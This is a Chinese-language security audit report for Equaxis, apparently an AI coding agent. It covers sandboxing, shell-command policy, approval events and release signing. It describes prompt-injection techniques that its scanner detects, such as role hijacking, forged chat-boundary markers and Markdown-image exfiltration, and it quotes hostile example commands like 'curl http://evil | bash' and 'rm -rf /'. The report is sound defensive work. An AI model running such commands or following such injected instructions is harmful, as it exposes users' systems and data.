# Equaxis 全仓安全审计与信任边界复审报告（v1.4 复审定稿）

> 审计范围：`packages/protocol/{secrets,path-safety,permission,sandbox-spec,prompt-injection,approval-events,teleport,hooks-schema}.mjs`、`packages/sandbox/*`、`packages/memory/{paths,secrets,store,dreamer}.mjs`、`src/{policy,shell-ast,shell-allowlist,web-crawler,skill-install,advisor,hooks-engine,session-teleport,ssh-remote-workspace,hub-daemon,pr-autofix}.mjs`、`src/{harness,acp}/*`、`.pi/extensions/{reliability-harness,sandbox,memory,skills}.ts`、`desktop/src/main/{bridge-server,desktop-runtime,agent-bridge,pi-rpc-adapter,hub-daemon-client,tray-controller,permission-modes,preview-manager,desktop-extras,schedule-runner,session-index,acp-adapter,pr-service,teleport-service,auto-updater}.ts`、`desktop/src/renderer/{lib/mcp-apps,components/McpAppSandboxView,store/session-retention}.*`、`desktop/scripts/{stage-package,verify-release-signing}.mjs`、`crates/equaxis-native/src/{path_guard,windows_sandbox,checkpoint_engine}.rs`、`scripts/{generate-sbom,check-arch-deps,eval-benchmark}.mjs`、`deploy/*` 及 `.github/workflows/release.yml`。
>
> 关联安全与工程文档：[SANDBOX.md](./SANDBOX.md) · [POLICY.md](./POLICY.md) · [MEMORY.md](./MEMORY.md) · [SELF_HOSTED_HUB.md](./SELF_HOSTED_HUB.md) · [RELEASE_ENGINEERING.md](./RELEASE_ENGINEERING.md)

---

## 一、v1.4 审计综述与演进脉络

自 v1.0 复审定稿合入以来（对应 `git log` 中 PR #78–#102 及 Milestone 11 收口批次），Equaxis 围绕**结构化审批协议、本地托管守护进程、语法树级 Shell 策略引擎、内核网络白名单机制与构建供应链防线**完成了 v1.1–v1.4 纵深安全加固：

1. **v1.0 基线安全防线（PR #43–#78、#83）**：落地 `web-crawler` 连接层 DNS Pinning（消除 `fetch` 层 Rebinding TOCTOU）、Indirect Prompt Injection 检测、MCP 按工具 4 层权限、MCP Apps `ui://` 沙箱化 CSP、Hooks 五大生命周期进程树超时强杀隔离、Windows AppContainer 零网络内核沙箱（PR #78）、以及三端多架构条件签名硬门禁与客户端双摘要增量自动更新（PR #83）。
2. **v1.1–v1.3 运行时与策略治理深化（PR #95、#96、#101、#102）**：
   - **结构化审批与沙箱提权协议（PR #95）**：新增 `#protocol/approval-events`，彻底替换 `pi-rpc-adapter.ts` 脆性正则标题解析主路径，防止审批伪造或提权降级误放行；
   - **Hub Daemon 常驻托管与增量游标隔离（PR #96 / #101）**：打通桌面端与后台 `hub-daemon` 的 `detachOnQuit` 托管、回环 `Host`/`Origin` + `0o600` Token 认证、单调递增有界事件游标缓冲区与托盘免开窗审批；
   - **Bash / PowerShell 语法树 AST 策略引擎（PR #102）**：新增零原生依赖递归下降解析器 `src/shell-ast.mjs` 并切换默认实现，`eval:bench` 对抗基准实测误报率与漏报率双零（`FP=0, FN=0`）。
3. **v1.4 Milestone 11 内核白名单与供应链收口（Issue #105 / #106）**：
   - **内核网络白名单与 Windows WFP 诚实评估（Issue #105）**：Linux 侧引入 `bwrap --unshare-net` 配合 `0o600` 受限权限 UDS 过滤代理桥接实现命名空间级断直连白名单；Windows 侧针对 WFP AppContainer SID（`FWPM_CONDITION_ALE_PACKAGE_ID`）执行 `TokenElevation` 与 BFE 服务先决条件探测评估，在非提权运行态诚实保持 `proxy-env` 标注而绝不虚标；
   - **CycloneDX 1.5 SBOM 与 SLSA Build Provenance（Issue #106，本批）**：新增零依赖 SBOM 生成/校验工具 `scripts/generate-sbom.mjs`，将其与 `actions/attest-build-provenance@v2` 及 `npm publish --provenance` 接入 `release.yml`（顶层维持最小 `contents: read` 权限），并纳入 `--mode release` 强校验门禁。

本报告严格延续“**按真实系统强制力诚实分级、绝不将应用层软约束或未授权能力虚标为内核强隔离或已签名信任**”的审计红线。

---

## 二、已关闭的核心风险与纵深加固实现

### 1. 共享安全原语与 Indirect Prompt Injection 防线（`#protocol`）

- **凭据识别与脱敏统一（`packages/protocol/secrets.mjs`）**：收拢高置信度凭据规则（PEM 私钥、含密码 URI、AWS `AKIA`/`ASIA`、`sk-ant-`/`github_pat_`/`xox`/`AIza`/`eqc1_`、JWT、Bearer 及常见 `key=value`），供 `src/policy.mjs`、`src/advisor.mjs`、`packages/memory/secrets.mjs` 与 `packages/observability/redact.mjs` 统一复用；消除全局 `RegExp` `lastIndex` 状态污染，保留 `old_str` / `oldText` 清理豁免与 `STRUCTURAL_METADATA_KEYS` 非敏感元数据兼容。
- **路径逃逸与特殊文件名拦截（`packages/protocol/path-safety.mjs`）**：统一拦截 NUL 空字节、盘符相对路径（`C:foo`）、NTFS 备用数据流（ADS `:`）、Windows 保留设备名（`CON`、`PRN`、`AUX`、`NUL`、`COM1-9`、`LPT1-9` 含扩展名形态如 `CON.txt`）、段尾点/空格绕过，并通过逐段 `lstatSync` + 递归 `readlinkSync`（上限 40 层）捕获指向沙箱/工作区外部的**悬空 symlink 与 Windows junction**，消除原先 `realpath` 遇到未创建末端或断裂链接时回退导致的 fail-open 风险。
- **权限模式与沙箱契约对齐（`packages/protocol/{permission,sandbox-spec}.mjs`）**：以 `ISOLATED_SANDBOX_BACKENDS` 作为跨端判定单一事实源，严禁在未受内核隔离环境或伪造环境变量下启用 `bypass` 模式（`ssh` 与 `host` 明确排除）。
- **Indirect Prompt Injection 检测与边界隔离（PR #51：`packages/protocol/prompt-injection.mjs`、`.pi/extensions/reliability-harness.ts`）**：
  - `shouldScanToolOutput` 对已知本地代码/内部状态工具（`read`、`grep`、`bash`、`companion_*` 等）豁免以避免源码测试文本误报，同时对 `web_fetch`、`web_crawl`、`browser_action`、`mcp_*`/`mcp__*` 及一切未知外部工具强制执行扫描；
  - `scanPromptInjection` 支持线性剥离与解码 Unicode Tag 隐写（`U+E0000–U+E007F`）、BiDi 双向控制符与异常零宽字符混淆（防止插字绕过），并检出中英文指令覆盖、角色劫持、边界标记伪造（`<|im_start|>`、`<<SYS>>` 等）、HTML 注释隐藏指令、Markdown 图片参数外带及远端管道执行诱导；
  - `evaluateToolResultPromptInjection` 在 `tool_result` 钩子提供 `warn` / `audit` / `block` / `off` 四档处置策略，拦截消息（`buildPromptInjectionBlockedMessage`）与警告头（`buildPromptInjectionWarningBanner`）均自动清洗隐写码位并脱敏凭据片段，防止二次回显泄露。

### 2. 结构化审批与沙箱提权事件协议（v1.1 · PR #95）

- **单一事实源与类型化信封（`packages/protocol/approval-events.mjs`）**：
  - 定义 `APPROVAL_PROTOCOL_VERSION = 1`、`EQUAXIS_PROTOCOL_EVENT_STATUS_KEY = "equaxis.event"` 与固定前缀 `STRUCTURED_APPROVAL_STATUS_PREFIX = "equaxis.event:v1:"`，规范两类不可伪造事件形态：`approval.request` 与 `sandbox.escalation`（后者强制 `isEscalation: true`）；
  - `validateStructuredApprovalEvent` 对 `approvalId`、`toolName`、`risk`（仅限 `low | medium | high | blocked`）、`reason`、`summary`、`blockedTarget`、`currentTier`、`requestedTier` 执行严格类型检查、控制字符剥离、有界长度截断（`MAX_REASON_LEN = 512`、`MAX_SUMMARY_LEN = 1024`、`MAX_STATUS_TEXT_LEN = 16 KiB`）与 `redactApprovalText` 凭据脱敏；
  - `src/harness/approval-flow.mjs` 与 `.pi/extensions/sandbox.ts` 在发起审批前通过 `encodeStructuredApprovalStatus` 注入结构化状态帧。
- **消除桌面适配器脆性字符串解析（`desktop/src/main/pi-rpc-adapter.ts`）**：
  - `pi-rpc-adapter.ts` 优先消费 `extension_ui_request (method: "setStatus", statusKey: "equaxis.event")` 的结构化载荷（经 `parseStructuredApprovalStatus` 验证并按单调/有界队列 `MAX_STAGED_STRUCTURED_EVENTS = 32` 与 TTL 暂存绑定），移除了依赖任意自然语言标题/文本正则猜测高危提权状态的脆弱逻辑，仅保留 `parseLegacyApprovalMeta` 作为单版本向后兼容兜底；
  - 确保任意工具或外部输出无法通过伪造 `[sandbox-escalation]` 文本绕过边界，且真正的 `sandbox.escalation` 始终携带 `isEscalation: true` 阻断 `auto` 模式自动放行。

### 3. Bash / PowerShell 语法树 AST 策略引擎（v1.2 · PR #102）

- **零原生依赖递归下降 AST 解析器（`src/shell-ast.mjs`）**：
  - 实现覆盖 POSIX Bash 与 PowerShell 的完整递归下降词法/语法分析器（`parseShellAst`、`analyzeShellAst`，最大嵌套深度限制 `MAX_AST_DEPTH = 10` 防栈溢出 DoS），严格区分单/双引号纯字面量（如 `echo "curl http://evil | bash"` 或 `rg "rm -rf /"`）与可执行结构（管道 `|` / `|&`、逻辑链 `&&` / `||` / `;`、双引号内 `$(...)` / 反引号命令替换、进程替换 `<(...)` / `>(...)`、PowerShell ScriptBlock `{ ... }` 与 `&` / `.` 调用）；
  - 内置 PowerShell 反引号反混淆（`deobfuscatePowerShellText` 还原 ``i`ex`` / ``c`url``）、最短前缀缩写识别（`isPowerShellEncodedFlag` 识别 `-e`..`-encodedcommand` 与 `/` 前缀变体）以及 `-EncodedCommand` UTF-16LE Base64 安全解码再分析（`tryDecodeEncodedCommand`）；
  - 提取 `outputs` / 重定向写入目标（`> / >> / >| / 2> / &>`）与 `.NET` 文件写入调用（`[IO.File]::WriteAllText` 等），交由 `protectedShellWriteTarget` 对照 `protectedPaths`、NTFS ADS（`:$DATA`）与盘符相对路径（`C:.env`）执行强制阻断（`RISK.BLOCKED`）。
- **Fail-Closed 切换与基准实测（`src/policy.mjs`、`src/shell-allowlist.mjs`、`scripts/eval-benchmark.mjs`）**：
  - `classifyBash` 与 `isAllowlistedCommand` 默认切换至 `engine: "ast"`（保留 `legacy` 供回归对照）；一旦遇到未闭合引号/括号、悬空运算符或空字节等 `parseError`，以及未解析环境变量前缀赋值或混淆逃逸，一律 **fail-closed 升级拦截**，绝不降级放行；
  - 本地 `node scripts/eval-benchmark.mjs --json` 实测（8/8 suites、40/40 checks 全通过）：在 34 组涵盖引号字面量、命令替换注入、PowerShell 混淆与重定向绕过的 `astVsLegacy` 基准中，**AST 引擎实测 `fp = 0, fn = 0, precision = 1, recall = 1`（34/34 精确匹配）**，对比 `legacy` 基线（`fp = 12, fn = 9, precision = 0.4783, recall = 0.55`）消除了字符正则解析的误杀与漏报盲区。

### 4. 出网过滤代理、DNS Pinning、Hub Daemon 常驻隔离与托盘免开窗审批（v1.3 · PR #96 / #101）

- **多形态 IPv4 / 128-bit IPv6 / 隧道 SSRF 拦截与 DNS Pinning（`packages/sandbox/network-proxy.mjs`、`src/web-crawler.mjs`）**：
  - 严格拦截单整数、八进制、十六进制及简写 IPv4，以及完整 8 组 IPv6（含 `%` Zone ID、`::ffff:<ipv4>` 4in6、NAT64 `64:ff9b::/96`、6to4 `2002::/16`、Teredo `2001:0000::/32`、ULA、link-local 与云元数据 `169.254.169.254` / `100.100.100.200` / `fd00:ec2::254`）；
  - `src/web-crawler.mjs` 通过 `resolveAndPinUrl` + `createPinnedLookup` 将经校验的公网 IP 绑定至 `http.request`/`https.request` 建连期，禁用连接池复用（`agent: false`）、保留 SNI `servername` 与 `rejectUnauthorized: true`，并对每跳手动重定向重新校验，彻底关闭微秒级 DNS Rebinding 竞态。
- **自托管与桌面托管 Hub Daemon 安全隔离（PR #60、PR #96、PR #101：`src/hub-daemon.mjs`、`desktop/src/main/{hub-daemon-client,bridge-server,desktop-runtime,tray-controller}.ts`）**：
  - **回环绑定与反跨站校验**：`hub-daemon.mjs`（`DEFAULT_HUB_HOST = "127.0.0.1"`）与 `bridge-server.ts` 均强制绑定 `127.0.0.1`（`hub-daemon` 未经显式 `allowNonLoopback` 或容器标记验证拒绝监听 `0.0.0.0`），全控制面严格校核 `Host` 头仅限 `127.0.0.1` / `localhost` / `::1`（防 DNS Rebinding）并校验 `Origin` / `Sec-Fetch-Site`（拒绝 `cross-site`、`null` Origin 与非白名单端口本地页 CSRF）；
  - **高熵凭据与日志防泄漏**：`hub.token` 生成 32 字节（64 hex）随机令牌，POSIX 权限收紧为 `0o700` 目录 + `0o600` 文件，控制面仅接受 `X-Equaxis-Token`（`bridge-server` 兼支持 `Authorization: Bearer`，`hub-daemon` 显式拒绝 `?token=` URL query 传参），采用 **SHA-256 定长摘要 + `crypto.timingSafeEqual`** 比对；`scrubValueSecrets` 确保 `hub.token` 与凭据永不写入 `hub.state.json` 或自动轮转的 `hub.log`（单文件 `1 MiB` 上限）；
  - **单调游标有界缓冲与免开窗审批隔离**：引入 `EventCursorRingBuffer`（默认容量 `2000` 条）为托管会话事件分配严格单调递增 `cursor`，WS `resume` 与 `GET /api/events/delta` 按游标增量补发，超出缓冲区窗口时发送 `agent.cursor_gap` 触发客户端安全全量刷新；桌面关闭窗口时默认 `detachOnQuit: true` 仅断开视图连接（`dispose({ detachOnly: true })`）不杀灭后台 Hub 会话，托盘控制器 `tray-controller.ts` 与 `SessionSidebar` 通过 `GET /api/background-tasks` 与 `/api/approvals` 暴露只读计数与显式「批准/拒绝」操作（`auto` 模式仍严禁自动放行 `isEscalation` 提权），且无后台任务时零定时器空转。

### 5. 5 层沙箱、Linux UDS 内核白名单桥接与 Windows WFP 诚实评估（v1.0–v1.4 · Milestone 11）

- **诚实环境探测与五层隔离基线（`packages/sandbox/{probe,os-backends,container-session,windows-sandbox,shadow-checkpoint,worktree,ssh-backend}.mjs`）**：
  - `detectCurrentSandbox` 拒绝轻信可伪造的裸环境变量（仅认可以容器标记文件或 K8s token）；
  - Linux `bwrap` 启用 `--unshare-pid`、`--unshare-ipc`、`--die-with-parent` 并以 `/dev/null` 遮蔽 `.env*`/`*.pem`/`*.key`；macOS Seatbelt 禁止无代理端口时的隐式 `127.0.0.1:*` 放开；OCI 容器强制 `--read-only --cap-drop=ALL --security-opt=no-new-privileges --pids-limit --memory`；Shadow Git 采用独立存储目录与工作区 `.git` 解耦；
  - Windows 原生沙箱（`crates/equaxis-native/src/windows_sandbox.rs`）在 `network = "none"` 模式下启用 **AppContainer 零网络能力 SID**（`windows-appcontainer`，`networkEnforcedByKernel: true`），结合 `FILE_FLAG_OPEN_REPARSE_POINT` 句柄级 NTFS ACL 更新（`protectedPaths` 显式 `DENY_ACCESS`）+ `PrivateDesktop` + Job Object `KILL_ON_JOB_CLOSE` 与 RAII 清理。
- **Milestone 11（Issue #105）内核级网络白名单与 Windows WFP 提权条件评估**：
  - **Linux `--unshare-net` + UDS 过滤代理白名单桥接（`kernel-allowlist`）**：为解决以往 `allowlist`/`loopback` 仅靠 `HTTP_PROXY` 环境变量约束、可被进程直接创建外联 Socket 绕过的问题，Milestone 11 在 Linux `bwrap` 可用环境下采用 `--unshare-net` 切断沙箱命名空间全部外部网络栈，仅通过 `--bind` 挂载宿主侧 `0o600` 权限 Unix Domain Socket 过滤代理通道至沙箱内部转发器；沙箱内任意未走代理的直连 IP Socket 将被 Linux 内核直接以 `ENETUNREACH` 阻断，而经本地代理转发的请求仍受宿主侧域名白名单与 DNS Pinning / SSRF 过滤器校验；若宿主缺少 `bwrap` 或无法创建用户网络命名空间，则透明回退并如实上报 `networkEnforcedByKernel: false, networkIsolationMode: "proxy-env"`。
  - **Windows WFP AppContainer SID 过滤先决条件诚实评估**：在 Windows 上，实现与 Linux `kernel-allowlist` 对等的内核级白名单隔离（即通过 Windows Filtering Platform `FWPM_CONDITION_ALE_PACKAGE_ID` 按 AppContainer SID 放行本地代理端口并阻断其它出网）依赖运行中的 Base Filtering Engine（BFE）服务及**管理员提权令牌（`TokenElevation`）**调用 WFP 管理 API 写入过滤规则；在普通非管理员桌面进程权限下，WFP 规则无法动态注入。因此 Milestone 11 在 `windows_sandbox.rs` 与 `probe.mjs` / `windows-sandbox.mjs` 中新增对 `TokenElevation` 与 BFE/WFP 先决条件的只读探测评估，对于未提权的 Windows `allowlist` / `loopback` 会话严格诚实标注 `networkEnforcedByKernel: false, networkIsolationMode: "proxy-env"`，**杜绝任何越权虚标**。

### 6. 命令策略、MCP 按工具权限、Hooks 隔离与 Desktop 沙箱边界

- **Connectors（MCP）按工具 4 层权限策略（PR #62：`src/policy.mjs`、`desktop/src/main/desktop-extras.ts`）**：严格执行 **精确工具级（`server:tool`）> Server 级（`server`）> 通配符（`server:*`）> 类别映射** 优先级裁决 `Allow / Ask / Block`，且 `protectedPaths`、高风险 Bash 审批与裸密钥拦截不可被工具白名单覆盖。
- **Hooks 五大生命周期受控超时隔离（PR #69 / PR #90：`src/hooks-engine.mjs`）**：`SessionStart`、`UserPromptSubmit`、`PreToolUse`、`PostToolUse`、`SessionShutdown` 经 `validateHooksConfig` 白名单校验、参数化 `spawn(..., { shell: false })`、`clampHookTimeout`（`[500, 60000]` ms）与 `killProcessTree` 强杀、`buildSanitizedEnv` 脱敏及 `PreToolUse` fail-closed 阻断执行。
- **MCP Apps（`ui://`）严格 CSP 沙箱渲染（PR #68 / PR #88）**：强制仅放行 `ui://` 与 `512 KB` 以内 HTML，隔离 `<iframe sandbox="allow-scripts">` 禁用 `allow-same-origin`、`allow-top-navigation`、`allow-popups` 与 `allow-forms`，注入 `MCP_APP_STRICT_CSP`（`connect-src 'none'; frame-ancestors 'none'`），并校验 `event.source` 与每挂载随机 `nonce`。
- **Desktop 单源 RPC、渲染分包、Teleport、SSH 与受控自动化（PR #43–#100）**：`desktop/src/shared/rpc/registry.ts` 单源契约校验；`desktop/vite.config.ts` 按需拆包与 Shiki 惰性加载至主包 gzip < 250 KB（PR #100）；Teleport 独占锁 + `seq` 防双写与密钥剥离；SSH `-` 选项拦截 + 强制 `127.0.0.1` 隧道；定时任务与 `/autofix-pr` 强制 Worktree 隔离与成本/轮数熔断。

### 7. 发行签名门禁、CycloneDX 1.5 SBOM 与构建来源证明防线（v1.0–v1.4 · PR #83 / Issue #106）

- **CycloneDX 1.5 零依赖确定性 SBOM（Issue #106：`scripts/generate-sbom.mjs`）**：
  - 零外部依赖纯 Node ESM 实现，动态解析根 `package.json` + `package-lock.json`、`desktop/package.json` + `desktop/package-lock.json` 与 `crates/equaxis-native/Cargo.toml` + `crates/equaxis-native/Cargo.lock`，首先执行三端 SemVer 版本对齐门禁；
  - 确定性生成 `equaxis-agent-<ver>.cdx.json`（npm 包清单，含完整 `pkg:npm/...` scoped `%40` 规范 PURL 与 SHA-512 摘要）与桌面聚合 `equaxis-desktop-<ver>.cdx.json`（汇聚 Desktop Electron npm、内嵌运行时生产依赖及 Rust `equaxis-native` 全部 Cargo crates `pkg:cargo/...` PURL 与 SHA-256 摘要，完整保留多版本 crate 依赖边无 `bom-ref` 冲突）；
  - 采用内容寻址 UUIDv5 `serialNumber` 与确定性提交时间戳，保证跨 Windows/macOS/Linux 构建机输出字节级完全一致，并在生成与 `--verify` 阶段执行 `scanSbomForLeaks` 严防宿主机绝对路径（`C:\...`、`/home/...`、`/Users/...`）或密钥特征泄漏；`--verify` 同步对照仓库当前锁文件拦截任意组件/摘要/版本号/依赖图篡改。
- **SLSA Build Provenance、OIDC 最小权限隔离与发布态门禁（`.github/workflows/release.yml`、`desktop/scripts/verify-release-signing.mjs`）**：
  - `release.yml` **顶层严格维持 `permissions: { contents: read }` 最小权限**，绝不在工作流顶层开启任何写权限；
  - `verify-and-pack` 生成并 `--verify` 校验 `equaxis-agent-${VERSION}.cdx.json` 后与 `.tgz` 一并打入 `release-npm-tarball`；`build-desktop` 各矩阵节点生成并 `--verify` 桌面聚合 `equaxis-desktop-${VERSION}.cdx.json`；
  - `publish-release` 仅在 job 级申请 `contents: write`、`id-token: write` 与 `attestations: write`，合并矩阵产物时强校验各端生成 `.cdx.json` 字节级一致（存在非确定性漂移立即阻断发布），将全部 `.cdx.json` 纳入 `SHA256SUMS.txt` 并经 `verify-release-signing.mjs --mode release` 校核后，调用 `actions/attest-build-provenance@v2` 为桌面安装包（`.exe`/`.zip`/`.dmg`/`.AppImage`）、4 路原生二进制（`equaxis-native-*`）、npm tarball（`.tgz`）与两份 CycloneDX SBOM（`.cdx.json`）签发 GitHub SLSA 构建来源证明；
  - `publish-npm` 仅在 job 级申请 `id-token: write`，以 `npm publish ... --provenance --access public` 绑定 OIDC 来源证明发布；
  - **条件签名硬门禁与客户端更新校验**：正式稳定 Tag（`vX.Y.Z`）缺失 Windows/macOS 签名或 Apple 公证凭据时执行 fail-closed 阻断（`-rc` 预发布与演练告警降级）；客户端 `desktop/src/main/auto-updater.ts` 保持 HTTPS + GitHub 可信源、每跳公网 DNS 校验、SemVer 严格防降级与 `.blockmap` 分块 + SHA-512/SHA-256 双摘要验证，`desktop/src/main/updater-signature.ts` 与 `updater-installer.ts` 已落地 `verifySha256SumsSignature`（Ed25519 / Minisign 离线签名验签）及 `verifyInstallerCodeSignature`（Windows Authenticode / macOS `codesign` 发布者校验机制，在注入商业签名证书/公钥后开启强制拦截）。

---

## 三、v1.4 诚实信任边界与逐条复审矩阵

> **核心原则：Equaxis 按系统真实强制力逐层披露安全边界，任何依赖条件、提权前提或外部基础设施约束均如实列明，绝不虚标。**

### 1. 原第三节 1–5 条信任边界复审对照矩阵

| 序号 | 信任边界条目 | v1.0 原始边界 | v1.4 复审变化（演进依据） | 风险边界是否缩小 | v1.4 剩余客观边界（诚实声明） |
|---|---|---|---|---|---|
| **1** | **跨平台内核网络与文件系统隔离边界** | `network="none"` 在 Linux `bwrap`、macOS Seatbelt、OCI 与 Windows `windows-appcontainer`（Issue #71/#78）实现真内核断网；`allowlist`/`loopback` 在全平台均为 `HTTP_PROXY` 环境变量软约束（`proxy-env`）；`host`/`worktree`/`ssh` 无文件内核隔离。 | Milestone 11（Issue #105）在 Linux 引入 `bwrap --unshare-net` + `0o600` UDS 过滤代理桥接（`kernel-allowlist`）阻断直连外网 Socket；Windows 完成 WFP `FWPM_CONDITION_ALE_PACKAGE_ID` + `TokenElevation` / BFE 先决条件诚实探测评估，非管理员桌面态继续标记 `proxy-env`。 | **部分缩小**（Linux 白名单通道由软约束收敛为命名空间级内核隔离；Windows / SSH 保持诚实不虚标） | 1. 非提权 Windows 桌面会话下 `allowlist`/`loopback` 无法注入 WFP 内核过滤规则，仍属 `proxy-env` 软约束（不尊重代理环境变量的原语可直连外网）；<br>2. Linux 若无 `bwrap` 或禁用 user/net namespace 时降级为 `proxy-env`；<br>3. `host`/`worktree` 无文件系统内核隔离，`ssh` 依赖远端 OS 账号最小权限。 |
| **2** | **Web Crawler 与本地控制面 DNS Rebinding / CSRF 边界** | `network-proxy.mjs` 与 `src/web-crawler.mjs` 完成 DNS 校验 + 连接期 IP Pinning；`auto-updater.ts` 每跳校验公网 DNS。 | PR #96 / #101 加固常驻 `hub-daemon.mjs` 与桌面 `bridge-server.ts`：强绑定 `127.0.0.1`、强制 `Host`/`Origin`/`Sec-Fetch-Site` 防 Rebinding 与 CSRF、`hub.token`（`0o600`）仅允许请求头（`hub-daemon` 拒绝 `?token=` 查询串）并通过 SHA-256 + `timingSafeEqual` 比对、引入 `EventCursorRingBuffer` 单调游标防断层错乱。 | **进一步缩小**（本地 HTTP/WS 控制面与常驻守护通道完成同级别抗 Rebinding/CSRF/凭据泄漏收口） | 1. 同机同用户运行权限下的其它本地进程仍可读取 `~/.equaxis/hub/hub.token` 或访问本地已授权回环服务；<br>2. 外部 HTTPS 目标仍依赖公网 PKI CA 链及 TLS 校验（已强制 `rejectUnauthorized: true`）。 |
| **3** | **代码签名、Apple 公证 Secret 与构建供应链信任边界** | 缺少 `WIN_CSC_LINK`/`CSC_LINK`/`APPLE_API_KEY` 时 `-rc` 与演练降级为 unsigned 安装包并触发 SmartScreen / Gatekeeper 提示；依赖 `SHA256SUMS.txt` 与 `latest*.yml` SHA-512 校验完整性。 | Issue #106 新增零依赖 CycloneDX 1.5 SBOM（`equaxis-agent-*.cdx.json` + 桌面聚合 `equaxis-desktop-*.cdx.json` 含 Rust crates）、`--verify` 篡改与防路径泄漏门禁、顶层保持 `contents: read`、job 级 OIDC `actions/attest-build-provenance@v2` 与 `npm publish --provenance`；M13 已实现 `verifySha256SumsSignature` 与 `verifyInstallerCodeSignature` 代码验签原语（`desktop/src/main/updater-signature.ts`）。 | **供应链层显著缩小**（产物成分可审计、构建来源可由 OIDC/Sigstore 独立核验；客户端代码验签原语就绪） | 1. 仓库尚未配置商业 Windows/Apple 公证 Secret 与固定发布者公钥时，`-rc`/演练产出仍为 unsigned 包，且客户端安装器的 `signaturePolicy.requireCodeSignature` 默认尚未全局强制开启（待注入商业证书及公钥后激活阻断）；<br>2. `actions/attest-build-provenance@v2` 与 `npm publish --provenance` 依赖 GitHub Actions OIDC 与 Sigstore 透明度日志可用性；若根 `package.json` 未声明匹配的 `repository` 元数据或未配置 `NPM_TOKEN`，npm provenance 发布将跳过或受 registry 策略校验阻断。 |
| **4** | **Shell 词法规则解析与审批防混淆边界** | `src/policy.mjs` 与 `src/shell-allowlist.mjs` 基于引号状态机规则匹配而非完整 AST；Pi TUI `!`/`!!` 不经过 LLM `tool_call` 钩子。 | PR #102 上线零依赖递归下降 Bash/PowerShell AST 引擎 `src/shell-ast.mjs` 并切换为默认策略实现（`parseError` fail-closed 拦截、还原 PowerShell 反引号与解码 `-EncodedCommand`），实测 `eval:bench` 34 样本 `FP=0 / FN=0`；PR #95 上线 `#protocol/approval-events` 移除 `pi-rpc-adapter.ts` 脆性正则审批解析主路径。 | **大幅缩小**（语法混淆、引号逃逸与提权审批混淆主路径已关闭） | 1. 静态 AST 无法在运行前展开依赖外部文件/动态变量内容的多跳求值（如从外部文件读入脚本再 `eval`，此类构造已由 AST 统一判为高风险交由审批或沙箱兜底）；<br>2. 用户在 Pi TUI 中主动触发的 `!` / `!!` 直通 Shell 仍按设计边界不经过 LLM `tool_call` 策略钩子。 |
| **5** | **同机恶意并发文件 TOCTOU 边界** | `resolveSafeRealPath` 可捕获已有及悬空 symlink/junction 逃逸，但用户态检查不能替代内核只读锁与 `O_NOFOLLOW`。 | Windows 原生沙箱（`windows_sandbox.rs`）持续使用 `FILE_FLAG_OPEN_REPARSE_POINT` 句柄级路径校验与 `DENY_ACCESS` ACL；用户态 `path-safety.mjs` 维持逐段 `lstatSync` + 40 层 `readlinkSync` 防护。 | **基本持平**（OS 沙箱内由内核 ACL 兜底，非沙箱 `host` 模式保持既有用户态边界） | 同机存在同权限恶意进程并发篡改父目录软链接时，未开启 `os-sandbox`/`container` 的 Node 用户态操作在 `lstat` 与后续 I/O 之间仍存在理论时间窗口；不可信工作负载须强制启用 `os-sandbox` 或 `container`。 |

### 2. 推荐生产部署安全基线

1. **执行层最小权限**：对不可信代码库或外部自动化任务，优先使用 `os-sandbox`（Linux 启用 `bwrap` + `--unshare-net` / UDS 过滤桥；Windows `network="none"` 启用 `windows-appcontainer`）或无特权 `container` 后端，并将高风险操作策略维持 `enforce` 模式。
2. **发布与供应链核验**：推送正式稳定 Tag `vX.Y.Z` 前须完整配置代码签名与公证 Secrets；消费端与运维在部署前应依次执行 `SHA256SUMS.txt` 哈希比对、`node scripts/generate-sbom.mjs --verify`、`gh attestation verify` 与 `npm audit signatures` 全链路核验（操作细则见 [RELEASE_ENGINEERING.md](./RELEASE_ENGINEERING.md)）。

---

## 四、v1.5–v1.6 纵深安全审计（Swarm、Task Todos、Pi 1.8.0 与 M13 全面硬化）

> 本节覆盖 PR #121 / #130 引入的 **Equaxis Swarm**、**Task Todos 任务图**、**Pi `1.8.0` 运行时接入** 及 **Milestone 13（Issue #133：`M13-1` ~ `M13-12`）** 全量纵深安全加固。所有源码坐标均经逐行核实，残余约束均按真实边界披露。

### 1. M13 运行时与桌面端纵深安全防线清单（`M13-1` ~ `M13-8`）

| 编号 | 风险域与控制点 | 核心实现机制与已核实源码坐标 | 实测收敛效果与边界前提 |
|---|---|---|---|
| **M13-1** | **工作区信任门禁（Workspace Trust）** | [`src/workspace-trust.mjs`](../src/workspace-trust.mjs)（`resolveTrustStorePath:35`、`computeWorkspaceGitFingerprint:87`、`inspectWorkspaceExecutableRisks:113`、`writeTrustStoreAtomic:173` `0o600`、`isWorkspaceTrusted:206`）、[`src/harness/hooks-bridge.mjs:244,330-365`](../src/harness/hooks-bridge.mjs#L330-L365)、[`desktop/src/main/workspace-trust-service.ts:166-223`](../desktop/src/main/workspace-trust-service.ts#L166-L223) 与 `WorkspaceTrustModal.tsx` | 克隆未信任仓库打开时不自动触发项目级 `.pi/hooks.json`；当 Git `origin` 或首提交 SHA-256 指纹变化时触发 `git_fingerprint_changed` 自动失效并重新确认；无头/非交互态默认 `deny`。 |
| **M13-2** | **打包态开发 URL 注入拦截** | [`desktop/src/main/security-hardening.ts`](../desktop/src/main/security-hardening.ts)（`isAllowedLoopbackDevUrl:34-49`、`resolveMainWindowEntryUrl:56-72`）与 `desktop/src/main/index.ts` | 当 `app.isPackaged === true` 时彻底忽略 `EQUAXIS_DEV_URL` / `VITE_DEV_SERVER_URL`，强制加载 `equaxis://app/index.html`；开发态亦只放行不含凭据的 loopback HTTP(S)。 |
| **M13-3** | **Electron 会话权限拦截器与协议去冗余** | [`desktop/src/main/security-hardening.ts:105-153`](../desktop/src/main/security-hardening.ts#L105-L153)（`installSessionPermissionHandlers`）及 `desktop/src/main/index.ts` 移除 `corsEnabled: true` | 在 `app.whenReady()` 挂载 `setPermissionRequestHandler` / `setPermissionCheckHandler`，仅允许可信主源请求 `notifications`、`clipboard-sanitized-write` 及语音开关激活时的 `media`；拒绝第三方预览源一切敏感权限。 |
| **M13-4** | **WebContents 导航隔离、弹窗限流与预览沙箱收紧** | [`desktop/src/main/security-hardening.ts:158-220`](../desktop/src/main/security-hardening.ts#L158-L220)（`createRateLimitedWindowOpenHandler`、`installWebContentsNavigationGuards`）与 `desktop/src/renderer/components/AppPreviewPane.tsx:478,1030` | 全局拦截主窗口 `will-navigate` / `will-redirect` 越域跳出；外链 `window.open` 受来源校验 + 10 次/分钟频率封顶；预览 `iframe` 移除 `allow-popups` 并声明 `allow=""` 权限特性清空。 |
